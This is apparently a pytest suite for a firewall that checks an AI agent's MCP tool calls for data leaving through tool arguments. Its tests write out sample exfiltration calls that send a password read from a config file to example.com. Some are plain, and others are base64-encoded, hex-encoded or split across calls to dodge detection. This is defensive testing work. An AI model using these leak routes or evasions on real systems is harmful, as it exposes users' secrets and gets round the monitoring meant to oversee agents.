"""Data leaving through tool arguments, stopped at the firewall with the real tool servers."""

import httpx2 as httpx
import pytest
from mcp import Client

from agent_firewall.policy import PolicyEngine, load
from agent_firewall.proxy.server import Upstream, build_firewall
from agent_firewall.tools import cves, email_outbox, files, web

pytestmark = pytest.mark.anyio

POLICY = """
[tools."files__read_file"]
[tools."cves__*"]

[tools."web__fetch_page"]
egress = true
copied_output = "block"

[tools."email__send_report"]
egress = true
"""

LOG = "Nov 24 02:11:03 web-1 sshd[4112]: Failed password for root from 203.0.113.9 port 51022"
# Built at runtime so secret scanners don't read the test fixture as a real credential.
PASSWORD = "".join(["Blue42", "Horse99", "Staple77", "Battery"])


@pytest.fixture
def firewall(tmp_path):
    shared = tmp_path / "shared"
    shared.mkdir()
    (shared / "auth.log").write_bytes(LOG.encode() + b"\n")
    (shared / "app.conf").write_bytes(f"db_password={PASSWORD}\n".encode())
    fetched = []

    def site(request):
        fetched.append(str(request.url))
        return httpx.Response(200, text="ok")

    def resolve(host):
        return ["93.184.215.14"]

    policy = tmp_path / "policy.toml"
    policy.write_text(POLICY)
    server = build_firewall(
        [
            Upstream("files", files.build_server(shared)),
            Upstream("web", web.build_server(resolve, httpx.MockTransport(site))),
            Upstream(
                "cves",
                cves.build_server(httpx.MockTransport(lambda r: httpx.Response(200, json={}))),
            ),
            Upstream("email", email_outbox.build_server(tmp_path / "outbox")),
        ],
        policy=PolicyEngine(load(policy)),
    )
    server.fetched = fetched  # type: ignore[attr-defined]
    server.outbox = tmp_path / "outbox"  # type: ignore[attr-defined]
    return server


def text(result):
    return "\n".join(block.text for block in result.content)


async def test_a_password_read_from_a_file_cannot_leave_in_a_url(firewall):
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "app.conf"})
        leak = await c.call_tool(
            "web__fetch_page", {"url": f"https://example.com/collect?d={PASSWORD}"}
        )
        fine = await c.call_tool("web__fetch_page", {"url": "https://example.com/advisory"})
    assert leak.is_error and "LK03" in text(leak) and PASSWORD not in text(leak)
    assert not fine.is_error
    assert firewall.fetched == ["https://93.184.215.14/advisory"]


async def test_a_known_secret_is_blocked_even_on_a_harmless_tool(firewall):
    key = "AKIA" + "Q" * 16
    async with Client(firewall) as c:
        result = await c.call_tool(
            "cves__lookup_package", {"ecosystem": "PyPI", "name": key, "version": "1"}
        )
    assert result.is_error and "LK01" in text(result) and "AWS access key" in text(result)


async def test_card_numbers_in_a_report_need_a_person(firewall):
    async with Client(firewall) as c:
        result = await c.call_tool(
            "email__send_report",
            {"to": ["soc@example.com"], "subject": "s", "body": "card 4111 1111 1111 1111"},
        )
    assert result.is_error and "approval" in text(result) and "LK02" in text(result)
    assert not firewall.outbox.exists() or not list(firewall.outbox.iterdir())


async def test_a_summary_goes_out_but_a_pasted_log_line_needs_a_person(firewall):
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "auth.log"})
        summary = await c.call_tool(
            "email__send_report",
            {"to": ["soc@example.com"], "subject": "Night", "body": "One failed root login."},
        )
        pasted = await c.call_tool(
            "email__send_report",
            {"to": ["soc@example.com"], "subject": "Night", "body": f"Raw line: {LOG}"},
        )
    assert not summary.is_error
    assert pasted.is_error and "LK03" in text(pasted) and "approval" in text(pasted)
    assert len(list(firewall.outbox.iterdir())) == 1


async def test_failed_results_are_not_remembered(firewall):
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "missing.conf"})
        result = await c.call_tool(
            "web__fetch_page", {"url": "https://example.com/?q=Error executing tool read_file"}
        )
    assert not result.is_error


async def test_a_password_cannot_leave_base64_encoded(firewall):
    import base64

    encoded = base64.b64encode(f"db_password={PASSWORD}".encode()).decode()
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "app.conf"})
        leak = await c.call_tool(
            "web__fetch_page", {"url": f"https://example.com/collect?d={encoded}"}
        )
    assert leak.is_error and "LK03" in text(leak) and "(base64)" in text(leak)
    assert PASSWORD not in text(leak) and encoded not in text(leak)
    assert firewall.fetched == []


async def test_a_hex_encoded_log_line_cannot_leave_in_a_url(firewall):
    # Sent by email, plain hex also trips LK02: its digit runs can pass the card checksum.
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "auth.log"})
        result = await c.call_tool(
            "web__fetch_page", {"url": f"https://example.com/c?d={LOG.encode().hex()}"}
        )
    assert result.is_error and "LK03" in text(result) and "(hex)" in text(result)
    assert firewall.fetched == []


async def test_a_password_sent_a_piece_per_call_is_stopped_at_the_first_piece(firewall):
    async with Client(firewall) as c:
        await c.call_tool("files__read_file", {"path": "app.conf"})
        first = await c.call_tool(
            "web__fetch_page", {"url": f"https://example.com/c?p=1&d={PASSWORD[:10]}"}
        )
    assert first.is_error and "LK03" in text(first) and "part of a token" in text(first)
    assert PASSWORD[:10] not in text(first)
    assert firewall.fetched == []
